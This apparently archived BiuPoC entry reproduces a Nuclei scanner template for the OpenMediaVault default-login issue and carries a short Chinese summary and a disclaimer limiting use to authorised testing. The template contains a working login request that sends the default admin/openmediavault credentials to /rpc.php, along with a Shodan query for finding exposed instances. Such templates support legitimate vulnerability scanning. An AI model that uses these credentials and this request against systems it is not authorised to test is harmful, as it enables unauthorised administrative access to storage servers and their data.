---
title: 'openmediavault-default-login: OpenMediaVault - Default Login'
cve: ''
severity: 高危
type: ''
vendor: openmediavault
product: OpenMediaVault
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openmediavault/openmediavault-default-login.yaml
biupoc_url: https://poc.biu.life/ti/LkSA20bwCFBp1YjUlYla7zRrjUEYX4SftXNind41jDehgROLkkJVYy2biKefiobeLWUMyOORtaThw3FEIrvkvXBLYlOH
references:
- https://www.unixtutorial.org/openmediavault-default-login/
- https://docs.openmediavault.org/en/latest/installation/
- https://forum.openmediavault.org/index.php?thread/52457-first-login-terminal/
- https://docs.openmediavault.org/en/8.x/faq.html
- https://github.com/openmediavault/openmediavault/issues/1749
- http://onnocenter.or.id/wiki/index.php/OpenMediaVault:_default_login
- https://wiki.friendlyelec.com/wiki/index.php/Getting_Started_with_OpenMediaVault6
---

# openmediavault-default-login: OpenMediaVault - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LkSA20bwCFBp1YjUlYla7zRrjUEYX4SftXNind41jDehgROLkkJVYy2biKefiobeLWUMyOORtaThw3FEIrvkvXBLYlOH) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenMediaVault
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: openmediavault-default-login

info:
  name: OpenMediaVault - Default Login
  author: DhiyaneshDK
  severity: high
  reference:
    - https://forum.openmediavault.org/index.php?thread/7784-default-login/
    - https://soltveit.org/openmediavault-default-password/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:openmediavault:openmediavault:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"OpenMediaVault"
    product: openmediavault
    vendor: openmediavault
  tags: default-login,openmediavault,vuln

http:
  - raw:
      - |
        POST /rpc.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"service":"Session","method":"login","params":{"username":"{{username}}","password":"{{password}}"},"options":null}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - openmediavault

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"authenticated":true'
          - '"permissions":'
        condition: and

      - type: word
        part: header
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 4a0a0047304502202498f7c31d88e2217ef25bbbcab4db6f6cc0f11c0c675871fa1d67bcd09f8fa8022100ee04f7599c7652d39ad43ce53236ebfe1885383b18f8064a36ce809cf9a06393:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_openmediavault-default-login-openmediavault-default-login.yaml`](../../pocs/2025/2025_openmediavault-default-login-openmediavault-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openmediavault/openmediavault-default-login.yaml
- https://www.unixtutorial.org/openmediavault-default-login/
- https://docs.openmediavault.org/en/latest/installation/
- https://forum.openmediavault.org/index.php?thread/52457-first-login-terminal/
- https://docs.openmediavault.org/en/8.x/faq.html
- https://github.com/openmediavault/openmediavault/issues/1749
- http://onnocenter.or.id/wiki/index.php/OpenMediaVault:_default_login
- https://wiki.friendlyelec.com/wiki/index.php/Getting_Started_with_OpenMediaVault6
